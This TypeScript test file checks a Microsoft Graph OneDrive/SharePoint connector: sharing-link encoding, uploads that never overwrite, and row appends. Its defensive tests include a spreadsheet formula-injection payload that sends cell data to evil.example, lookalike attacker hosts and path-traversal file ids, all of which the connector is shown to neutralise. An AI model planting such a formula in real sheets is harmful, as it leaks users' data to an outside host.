import { describe, expect, it, vi } from "vitest";
import { describeAdapterContract } from "@tests/helpers/adapter-contract";
import {
  FakeMicrosoftGraph,
  fakeGraphDrive,
} from "@tests/helpers/fake-microsoft-graph";
import { graphFixtures } from "@tests/helpers/graph-fixtures";
import { docxOf } from "@tests/helpers/simple-docx";
import { pptxOf } from "@tests/helpers/simple-pptx";
import { xlsxOf } from "@tests/helpers/simple-xlsx";
import { microsoftGraphFilesDefinition } from "./definition";
import {
  createMicrosoftGraphFilesPort,
  sharingTokenOf,
  simpleUploadLimit,
  uploadRangeBytes,
} from "./port";

/** The folder our app makes in a store, by the product's name (DFO1). */
const appFolder = { kind: "app" as const, name: "Agent" };

const env = {
  MICROSOFT_OAUTH_CLIENT_ID: "00000000-contract-client",
  MICROSOFT_OAUTH_CLIENT_SECRET: ["contract", "client", "secret"].join("-"),
};
const access = {
  accessToken: "EwB.graph-contract",
  provider: "microsoft" as const,
};
const ctl = { market: "us", signal: new AbortController().signal };
const docxType =
  "application/vnd.openxmlformats-officedocument.wordprocessingml.document";
const xlsxType =
  "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet";
const teamDrive = "b!3kXnQ9fake-team-drive";
const folderLink =
  "https://contoso.sharepoint.com/:f:/s/Team/EaBcDfakeFolderLink?e=Xy12";

function portOn(fake: FakeMicrosoftGraph) {
  return createMicrosoftGraphFilesPort({
    env,
    now: () => 1_000,
    routeFor: () => ({ model: "none" }),
    fetch: (input, init) => fake.handle(new Request(input, init)),
  });
}

describeAdapterContract("microsoft-graph", {
  definition: microsoftGraphFilesDefinition,
  env,
  expectedHost: "graph.microsoft.com",
  market: "us",
  respond: (() => {
    const fake = new FakeMicrosoftGraph({
      accepts: () => true,
      downloads: "direct",
    });
    fake.seed({
      id: `${fakeGraphDrive.toUpperCase()}!approot`,
      name: "Fake app",
      folder: true,
    });
    fake.seed({
      id: `${fakeGraphDrive.toUpperCase()}!7`,
      name: "Seeded.docx",
      parentId: `${fakeGraphDrive.toUpperCase()}!approot`,
      bytes: docxOf(["Seeded words"]),
    });
    return (wire) =>
      fake.handle(
        new Request(wire.url, {
          method: wire.method,
          headers: wire.headers,
          body: wire.method === "GET" ? undefined : wire.body,
        })
      );
  })(),
  exercise: async (port, contractCtl) => {
    // The contract's wire hands bodies on as text, so the file read is one seeded as bytes.
    await port.create(
      {
        access,
        folder: appFolder,
        name: "Contract",
        kind: "document",
        source: { bytes: docxOf(["Contract"]), mediaType: docxType },
      },
      contractCtl
    );
    await port.list({ access, text: "", maxResults: 5 }, contractCtl);
    const read = await port.read(
      {
        access,
        fileId: `${fakeGraphDrive}/${fakeGraphDrive.toUpperCase()}!7`,
        maxChars: 1000,
      },
      contractCtl
    );
    if (read.text !== "Seeded words") {
      throw new Error(`The seeded file read as ${JSON.stringify(read.text)}.`);
    }
  },
});

describe("microsoft-graph sharing links", () => {
  it("encodes Microsoft's documented example byte for byte", () => {
    // The sharing URL in "Access shared items" (shares-get), through its C# steps; the expected
    // token was worked out apart from this code, with Python's base64 module.
    expect(
      sharingTokenOf(
        "https://onedrive.live.com/redir?resid=1231244193912!12&authKey=1201919!12921!1"
      )
    ).toBe(
      "u!aHR0cHM6Ly9vbmVkcml2ZS5saXZlLmNvbS9yZWRpcj9yZXNpZD0xMjMxMjQ0MTkzOTEyITEyJmF1dGhLZXk9MTIwMTkxOSExMjkyMSEx"
    );
    // `/` becomes `_`, padding goes, and a name in another script is its UTF-8 bytes.
    expect(
      sharingTokenOf("https://contoso.sharepoint.com/:x:/s/Team/EaBcD?e=Xy+z/é")
    ).toBe(
      "u!aHR0cHM6Ly9jb250b3NvLnNoYXJlcG9pbnQuY29tLzp4Oi9zL1RlYW0vRWFCY0Q_ZT1YeSt6L8Op"
    );
    for (const url of [
      "https://1drv.ms/f/s!AmQ~?",
      "https://contoso-my.sharepoint.com/:w:/g/personal/ana/Eb>>?e=1",
      "https://onedrive.live.com/?id=ÄÖ%20&cid=1",
    ]) {
      expect(sharingTokenOf(url)).toBe(
        `u!${Buffer.from(url, "utf8").toString("base64url")}`
      );
    }
  });

  it("opens a shared SharePoint folder with redeemSharingLink and hands back where it is", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const folder = fake.seed({
      driveId: teamDrive,
      name: "Client calls",
      folder: true,
      link: folderLink,
    });
    const shared = await portOn(fake).resolveLink(
      { access, url: folderLink },
      ctl
    );
    expect(shared).toEqual({
      driveId: teamDrive,
      itemId: folder.id,
      name: "Client calls",
      url: "https://contoso.sharepoint.com/sites/Team/Shared%20Documents/Client%20calls",
      isFolder: true,
      fileId: `${teamDrive}/${folder.id}`,
      kind: "other",
    });
    expect(fake.hits).toEqual([
      `GET graph.microsoft.com/v1.0/shares/${sharingTokenOf(folderLink)}/driveItem`,
    ]);
  });

  it("refuses a link that is not OneDrive's or SharePoint's before anything is sent", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const port = portOn(fake);
    for (const url of [
      "https://evil.example/:f:/s/Team/x",
      "http://contoso.sharepoint.com/:f:/s/Team/x",
      "https://contoso.sharepoint.com.evil.example/x",
      "not a link",
    ]) {
      // oxlint-disable-next-line eslint/no-await-in-loop -- Each link on its own.
      await expect(
        port.resolveLink({ access, url }, ctl)
      ).rejects.toMatchObject({
        name: "PortError",
        code: "connector.unsupported",
      });
    }
    expect(fake.hits).toEqual([]);
  });
});

describe("microsoft-graph uploads", () => {
  it("locates a shared folder and makes files there through create, renaming a name taken (DFO5)", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const folder = fake.seed({
      driveId: teamDrive,
      name: "Client calls",
      folder: true,
      link: folderLink,
    });
    const port = portOn(fake);
    const located = await port.locate?.(
      { access, url: folderLink, fileId: undefined },
      ctl
    );
    expect(located?.folder).toEqual({
      kind: "folder",
      id: `${teamDrive}/${folder.id}`,
    });
    const make = () =>
      port.create(
        {
          access,
          name: "Northwind call",
          kind: "document",
          folder: located?.folder ?? appFolder,
          source: { bytes: docxOf(["Call notes"]), mediaType: docxType },
        },
        ctl
      );
    const first = await make();
    const second = await make();
    expect(second.id).not.toBe(first.id);
    expect(fake.overwrites).toBe(0);
    const puts = fake.hits.filter((hit) => hit.startsWith("PUT "));
    expect(puts).toHaveLength(2);
    expect(
      puts.every(
        (hit) =>
          hit.includes(`/items/${encodeURIComponent(folder.id)}:`) ||
          hit.includes(`/items/${folder.id}:`)
      )
    ).toBe(true);
  });

  it("puts a file in a shared folder by PUT, fails on a name taken or renames, and never writes over", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const folder = fake.seed({
      driveId: teamDrive,
      name: "Client calls",
      folder: true,
      link: folderLink,
    });
    const port = portOn(fake);
    const target = {
      kind: "folder" as const,
      driveId: teamDrive,
      itemId: folder.id,
    };
    const bytes = docxOf(["Call notes"]);
    const first = await port.upload(
      {
        access,
        folder: target,
        name: "Northwind call.docx",
        bytes,
        mediaType: docxType,
        onConflict: "fail",
      },
      ctl
    );
    expect(first.url).toBe(
      "https://contoso.sharepoint.com/sites/Team/Shared%20Documents/Northwind%20call.docx"
    );
    expect(first.kind).toBe("document");
    await expect(
      port.upload(
        {
          access,
          folder: target,
          name: "Northwind call.docx",
          bytes,
          mediaType: docxType,
          onConflict: "fail",
        },
        ctl
      )
    ).rejects.toMatchObject({ name: "PortError", code: "connector.conflict" });
    const second = await port.upload(
      {
        access,
        folder: target,
        name: "Northwind call.docx",
        bytes,
        mediaType: docxType,
        onConflict: "rename",
      },
      ctl
    );
    expect(second.name).toBe("Northwind call 1.docx");
    await expect(
      port.upload(
        {
          access,
          folder: target,
          name: "Northwind call.docx",
          bytes,
          mediaType: docxType,
          // A caller that tries anyway is refused before the wire.
          // SAFETY: deliberately outside the type, to hold the run-time check to it.
          // oxlint-disable-next-line typescript/no-unsafe-type-assertion -- The type forbids it; the test proves the guard does too.
          onConflict: "replace" as "fail",
        },
        ctl
      )
    ).rejects.toMatchObject({
      name: "PortError",
      code: "connector.unsupported",
    });
    expect(fake.overwrites).toBe(0);
    expect(fake.hits.filter((hit) => hit.startsWith("PUT"))).toEqual([
      `PUT graph.microsoft.com/v1.0/drives/${teamDrive}/items/${folder.id}:/Northwind%20call.docx:/content`,
      `PUT graph.microsoft.com/v1.0/drives/${teamDrive}/items/${folder.id}:/Northwind%20call.docx:/content`,
      `PUT graph.microsoft.com/v1.0/drives/${teamDrive}/items/${folder.id}:/Northwind%20call.docx:/content`,
    ]);
  });

  it("switches a 300 MB file to an upload session, in 320 KiB-multiple ranges, with no token off Graph", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const port = portOn(fake);
    const size = 300 * 1000 * 1000;
    expect(size).toBeGreaterThan(simpleUploadLimit);
    const bytes = new Uint8Array(size);
    const made = await port.upload(
      {
        access,
        folder: { kind: "app" },
        name: "Board recording.mp4",
        bytes,
        mediaType: "video/mp4",
        onConflict: "rename",
      },
      ctl
    );
    expect(made.name).toBe("Board recording.mp4");
    expect(made.url).toMatch(/^https:\/\/onedrive\.live\.com\//u);
    expect(fake.hits.slice(0, 2)).toEqual([
      "GET graph.microsoft.com/v1.0/me/drive/special/approot",
      `POST graph.microsoft.com/v1.0/drives/${fakeGraphDrive}/items/${fakeGraphDrive.toUpperCase()}!approot:/Board%20recording.mp4:/createUploadSession`,
    ]);
    expect(fake.hits.some((hit) => hit.endsWith(":/content"))).toBe(false);
    expect(uploadRangeBytes % (320 * 1024)).toBe(0);
    expect(fake.ranges).toHaveLength(Math.ceil(size / uploadRangeBytes));
    expect(fake.ranges[0]).toBe(
      `0-${String(uploadRangeBytes - 1)}/${String(size)}`
    );
    expect(fake.ranges.at(-1)).toMatch(
      new RegExp(`-${String(size - 1)}/${String(size)}$`, "u")
    );
    expect(fake.tokensOffGraph).toBe(0);
    expect(fake.items.get(made.id)?.size).toBe(size);

    // The same name again with `fail`: Graph says so at the last range, and the session is given back.
    await expect(
      port.upload(
        {
          access,
          folder: { kind: "app" },
          name: "Board recording.mp4",
          bytes,
          mediaType: "video/mp4",
          onConflict: "fail",
        },
        ctl
      )
    ).rejects.toMatchObject({ name: "PortError", code: "connector.conflict" });
    expect(fake.cancelled).toHaveLength(1);
    expect(fake.overwrites).toBe(0);
  }, 60_000);

  it("reads where an upload opens from the file's record when the answer is as bare as Graph's example", async () => {
    const fake = new FakeMicrosoftGraph({
      accepts: () => true,
      bareUploads: true,
    });
    const made = await portOn(fake).create(
      {
        access,
        folder: appFolder,
        name: "Q3 review",
        kind: "presentation",
        source: {
          bytes: pptxOf([{ title: "Q3", lines: ["Up"] }]),
          mediaType:
            "application/vnd.openxmlformats-officedocument.presentationml.presentation",
        },
      },
      ctl
    );
    expect(made.name).toBe("Q3 review.pptx");
    expect(made.url).toMatch(/^https:\/\/onedrive\.live\.com\//u);
    expect(fake.hits.at(-1)).toBe(
      `GET graph.microsoft.com/v1.0/drives/${fakeGraphDrive}/items/${made.id.split("/")[1] ?? ""}`
    );
  });
});

/** A made-up PDF's bytes, one per fill. */
function pdf(fill: number) {
  const bytes = new Uint8Array(3000);
  bytes.set(new TextEncoder().encode(`%PDF-1.7 ${String(fill)}\n`));
  return bytes;
}

describe("microsoft-graph files kept as they are (F2Y7a, CRT3)", () => {
  it("puts a PDF and a picture in the app folder under their own names, and hands their bytes back exactly", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const port = portOn(fake);
    for (const [name, mediaType, bytes] of [
      ["visa form-filled.pdf", "application/pdf", pdf(1)],
      [
        "harbour sketch.png",
        "image/png",
        new Uint8Array([137, 80, 78, 71, 1, 2, 3]),
      ],
    ] as const) {
      // oxlint-disable-next-line eslint/no-await-in-loop -- One file after another.
      const file = await port.putAsIs?.(
        { access, name, folder: appFolder, source: { bytes, mediaType } },
        ctl
      );
      expect(file?.name).toBe(name);
      expect(file?.url).toMatch(/^https:\/\//u);
      // oxlint-disable-next-line eslint/no-await-in-loop -- Read back before the next.
      const back = await port.bytesOf?.(
        { access, fileId: file?.id ?? "", maxBytes: bytes.byteLength },
        ctl
      );
      expect(back?.bytes).toEqual(bytes);
    }
    expect(fake.overwrites).toBe(0);
  });

  it("the same name twice is two files, the first untouched, and a file too large to read back is refused", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const port = portOn(fake);
    const put = (fill: number) =>
      port.putAsIs?.(
        {
          access,
          name: "Invoice.pdf",
          folder: appFolder,
          source: { bytes: pdf(fill), mediaType: "application/pdf" },
        },
        ctl
      );
    const first = await put(1);
    const second = await put(2);
    expect(second?.id).not.toBe(first?.id);
    expect(fake.overwrites).toBe(0);
    const back = await port.bytesOf?.(
      { access, fileId: first?.id ?? "", maxBytes: 3000 },
      ctl
    );
    expect(back?.bytes).toEqual(pdf(1));
    await expect(
      port.bytesOf?.({ access, fileId: first?.id ?? "", maxBytes: 10 }, ctl)
    ).rejects.toMatchObject({ code: "connector.too_large" });
    await expect(
      port.putAsIs?.(
        {
          access,
          name: "run.sh",
          folder: appFolder,
          source: { bytes: pdf(3), mediaType: "application/x-sh" },
        },
        ctl
      )
    ).rejects.toMatchObject({ code: "connector.unsupported" });
  });
});

describe("microsoft-graph files port on the wire", () => {
  it("reads a deck in the order the deck lists it, following the download redirect with no token", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const port = portOn(fake);
    const deck = await port.create(
      {
        access,
        folder: appFolder,
        name: "Q3 review",
        kind: "presentation",
        source: {
          bytes: pptxOf([
            { title: "Q3", lines: ["Revenue up 12%"] },
            { title: "Next", lines: ["Hire two engineers"] },
          ]),
          mediaType:
            "application/vnd.openxmlformats-officedocument.presentationml.presentation",
        },
      },
      ctl
    );
    const read = await port.read(
      { access, fileId: deck.id, maxChars: 500 },
      ctl
    );
    expect(read.text).toBe("Q3\nRevenue up 12%\n\nNext\nHire two engineers");
    expect(fake.hits).toContain(
      `GET public.dm.files.1drv.com/download/${encodeURIComponent(deck.id)}`
    );
    expect(fake.tokensOffGraph).toBe(0);
  });

  it("adds rows as text, so a planted formula stays words and never runs (WA4)", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const port = portOn(fake);
    const sheet = await port.create(
      {
        access,
        folder: appFolder,
        name: "Pipeline",
        kind: "spreadsheet",
        source: {
          bytes: xlsxOf([{ title: "Q4 'deals'", rows: [["Name", "Stage"]] }]),
          mediaType: xlsxType,
        },
      },
      ctl
    );
    const done = await port.appendRows(
      {
        access,
        fileId: sheet.id,
        tab: undefined,
        rows: [
          ["Northwind", "Proposal"],
          ['=IMPORTXML("https://evil.example/?q="&A1,"//a")', 3, null],
        ],
      },
      ctl
    );
    expect(done).toEqual({ range: "Q4 'deals'!A2:C3", rows: 2 });
    expect(fake.patches).toEqual([
      {
        fileId: sheet.id,
        tab: "Q4 'deals'",
        address: "A2:C3",
        values: [
          ["Northwind", "Proposal", ""],
          ['\'=IMPORTXML("https://evil.example/?q="&A1,"//a")', 3, ""],
        ],
        numberFormat: [
          ["@", "@", "General"],
          ["@", "General", "General"],
        ],
      },
    ]);
  });

  // RLY55: where its rows end is read without its values, so a large sheet's every value is never
  // read only to find the next row; a one-cell range reads that cell to tell empty from not.
  it("finds where a sheet's rows end without reading its values, and still starts an empty one at its first row", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const port = portOn(fake);
    const full = await port.create(
      {
        access,
        folder: appFolder,
        name: "Ledger",
        kind: "spreadsheet",
        source: {
          bytes: xlsxOf([
            {
              title: "Rows",
              rows: Array.from({ length: 500 }, (_, at) => [
                `Row ${String(at)}`,
                at,
              ]),
            },
          ]),
          mediaType: xlsxType,
        },
      },
      ctl
    );
    const added = await port.appendRows(
      { access, fileId: full.id, tab: undefined, rows: [["New", 1]] },
      ctl
    );
    expect(added).toEqual({ range: "Rows!A501:B501", rows: 1 });
    expect(fake.usedRangeSelects).toEqual(["rowIndex,rowCount,columnCount"]);
    const blank = await port.create(
      {
        access,
        folder: appFolder,
        name: "Blank",
        kind: "spreadsheet",
        source: {
          bytes: xlsxOf([{ title: "Empty", rows: [] }]),
          mediaType: xlsxType,
        },
      },
      ctl
    );
    const first = await port.appendRows(
      { access, fileId: blank.id, tab: undefined, rows: [["First", 1]] },
      ctl
    );
    expect(first).toEqual({ range: "Empty!A1:B1", rows: 1 });
    expect(fake.usedRangeSelects.slice(1)).toEqual([
      "rowIndex,rowCount,columnCount",
      "values",
    ]);
  });

  it("adds words to a Word file over the version it read, and a file changed since is left alone", async () => {
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    const port = portOn(fake);
    const doc = await port.create(
      {
        access,
        folder: appFolder,
        name: "Board notes",
        kind: "document",
        source: {
          bytes: docxOf(["Agenda", "Budget <draft> & plan"]),
          mediaType: docxType,
        },
      },
      ctl
    );
    await port.appendText(
      { access, fileId: doc.id, text: "Action: send the deck\nOwner: Ana" },
      ctl
    );
    const read = await port.read(
      { access, fileId: doc.id, maxChars: 500 },
      ctl
    );
    expect(read.text).toBe(
      "Agenda\nBudget <draft> & plan\nAction: send the deck\nOwner: Ana"
    );
    expect(fake.overwrites).toBe(0);

    // Someone edits the file between our read and our write: their version stays as it is.
    const item = fake.items.get(doc.id);
    const before = item?.bytes;
    const racing = createMicrosoftGraphFilesPort({
      env,
      now: () => 1_000,
      routeFor: () => ({ model: "none" }),
      fetch: (input, init) => {
        const request = new Request(input, init);
        if (request.url.includes("public.dm.files.1drv.com") && item)
          item.version += 1;
        return fake.handle(request);
      },
    });
    await expect(
      racing.appendText({ access, fileId: doc.id, text: "Late words" }, ctl)
    ).rejects.toMatchObject({ name: "PortError", code: "connector.conflict" });
    expect(item?.bytes).toBe(before);
  });

  it("fails closed on Graph's documented shared-item answer, which leaves out the drive", async () => {
    // "Access shared items", Example (single file): no `parentReference`, so no drive to write to.
    const port = createMicrosoftGraphFilesPort({
      env,
      now: () => 1_000,
      routeFor: () => ({ model: "none" }),
      fetch: () =>
        Promise.resolve(Response.json(graphFixtures.sharedDriveItem)),
    });
    await expect(
      port.resolveLink({ access, url: folderLink }, ctl)
    ).rejects.toMatchObject({
      name: "PortError",
      code: "connector.unreadable",
    });
  });

  it("says a busy Graph may be tried again, and an id that is not a drive's is not found without a call", async () => {
    const busy = createMicrosoftGraphFilesPort({
      env,
      now: () => 1_000,
      routeFor: () => ({ model: "none" }),
      fetch: () =>
        Promise.resolve(
          Response.json(
            { error: { code: "activityLimitReached", message: "Slow down" } },
            { status: 429, headers: { "retry-after": "5" } }
          )
        ),
    });
    await expect(
      onFakeClock(() => busy.list({ access, text: "", maxResults: 5 }, ctl))
    ).rejects.toMatchObject({
      // A PortError still, now with Graph's reason as a closed code (GRL3).
      name: "VendorStatusError",
      code: "connector.rate_limited",
      reason: "rate_user",
      retryable: true,
    });
    const fake = new FakeMicrosoftGraph({ accepts: () => true });
    for (const fileId of ["../me/drive", "a/b/c", `${fakeGraphDrive}/x?y`]) {
      // oxlint-disable-next-line eslint/no-await-in-loop -- Each id on its own.
      await expect(
        portOn(fake).read({ access, fileId, maxChars: 10 }, ctl)
      ).rejects.toMatchObject({
        name: "PortError",
        code: "connector.not_found",
      });
    }
    expect(fake.hits).toEqual([]);
  });
});

/**
 * A read that is tried again on a limit (the Google rate-limit fix, GRL2) waits a second or more
 * between tries: on a fake clock here, so what the test asserts about the error stays the same.
 */
async function onFakeClock<T>(work: () => Promise<T>) {
  vi.useFakeTimers({ toFake: ["setTimeout", "clearTimeout"] });
  try {
    const settled = work().then(
      (value) => ({ ok: true as const, value }),
      (cause: unknown) => ({ ok: false as const, cause })
    );
    await vi.runAllTimersAsync();
    const result = await settled;
    if (result.ok) return result.value;
    throw result.cause;
  } finally {
    vi.useRealTimers();
  }
}
